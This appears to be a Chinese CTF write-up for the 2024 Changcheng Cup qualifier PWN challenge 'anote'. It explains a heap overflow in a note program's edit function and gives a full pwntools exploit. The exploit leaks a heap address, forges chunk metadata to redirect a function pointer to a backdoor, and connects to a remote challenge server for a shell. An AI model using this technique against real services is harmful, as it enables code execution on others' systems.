---
赛事: 长城杯
届次: 第二届（暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 初赛
题目: anote
方向: PWN
来源: https://cloud.tencent.com/developer/article/2477739、https://xz.aliyun.com/t/16789、https://oceanzbz.github.io/2024/12/30/CTF/WP/2024Ciscn-%E9%95%BF%E5%9F%8E%E6%9D%AFWp、附件 anote.zip
抓取时间: 2026-12-13
完整度: 完整
---

# anote · 长城杯 2024 初赛

## 题面

> 看起来可以当便签使，诶，不对，怎么输多了就出错了。。。。。。

解出 535 队 / 分值 50。checksec 显示**未开启 PIE**。程序有 `add` / `edit` / `show` 三个函数，**没有 `free`**。

## 程序逻辑

- `add()`：创建一个 0x20 大小的 chunk。
- `show(idx)`：输出 chunk 内容。
- `edit(idx, data)`：编辑 chunk，长度参数可控 —— 这里就是漏洞点。

有个 **gift**：`show` 时会输出 heap 地址，后续可以利用。

## 漏洞点：`edit` 的函数调用

`edit` 里存在 `(void (__cdecl *)(_DWORD))(&ptr_chunk + idx)` 形式的**函数指针调用**，指针来自可控的 chunk 内容。构造合适的 chunk 就能把调用目标改成 backdoor 函数地址，从而执行 shellcode / 命令执行。

`backdoor_addr = 0x080489CE`（非 PIE，地址固定）。

## EXP（ZeroPointZero 战队原文）

```python
from pwn import *
context(log_level='debug', arch='i386', os='linux')
pwnfile = "./note"
io = remote("39.106.48.123", 34583)
# io = process(pwnfile)
elf = ELF(pwnfile)

def add():
    io.sendlineafter(b"Choice>>", b"1")

def show(idx):
    io.sendlineafter(b"Choice>>", b"2")
    io.sendlineafter(b"index: ", str(idx))

def edit(idx, data):
    io.sendlineafter(b"Choice>>", b"3")
    io.sendlineafter(b"index: ", str(idx))
    io.sendlineafter(b"len: ", str(len(data)))
    io.recvuntil(b"content: ")
    io.sendline(data)

backdoor_addr = 0x080489CE
add()
add()
show(0)
io.recvuntil(b"gift: 0x")
gift_addr = int(io.recv(7), 16)
print("gift----------------> :", hex(gift_addr))
edit(0, p32(backdoor_addr) + p32(0)*4 + p32(0x21) + p32(gift_addr+8))
edit(1, b"aaaa")
io.interactive()
```

关键点：`show(0)` 从 gift 泄漏 heap 地址 → `edit(0, ...)` 伪造函数指针与 chunk 元数据（`0x21` 是 size，`gift_addr+8` 是伪造的 next 指针）→ `edit(1, ...)` 触发 backdoor 调用。

## 状态

`完整度: 完整` —— 漏洞点、gift 泄漏、backdoor 地址、完整 exp 均来自 ZeroPointZero 战队公开 WP（腾讯开发者社区 / 先知 / oceanzbz 三处同源转载）。

## 参考

- ZeroPointZero《第二届"长城杯"铁人三项赛(防护赛)初赛WriteUP》 <https://cloud.tencent.com/developer/article/2477739>
- 先知同源 <https://xz.aliyun.com/t/16789>
- oceanzbz 同源 <https://oceanzbz.github.io/2024/12/30/CTF/WP/2024Ciscn-%E9%95%BF%E5%9F%8E%E6%9D%AFWp>
